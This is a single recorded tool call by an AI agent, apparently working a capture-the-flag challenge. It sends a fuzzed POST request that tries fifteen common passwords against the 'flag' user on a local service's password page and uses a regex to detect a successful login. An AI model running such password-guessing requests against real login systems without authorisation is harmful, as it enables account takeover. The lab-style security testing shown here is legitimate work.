# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"password":"{{params(p)}}","user_id":"10019","username":"flag"},"fuzztag":true,"identifier":"brute_flag_pwd_dryrun","max-body-size":300,"max-requests":15,"method":"POST","redirect-times":0,"regexp-match":"Incorrect|dashboard","timeout":10,"url":"http://127.0.0.1:32825/password/flag","variables":{"p":["flag","flag123","flag1234","flagflag","admin","password","123456","letmein","welcome","qwerty","secret","changeme","test","guest","root"]}}}
```

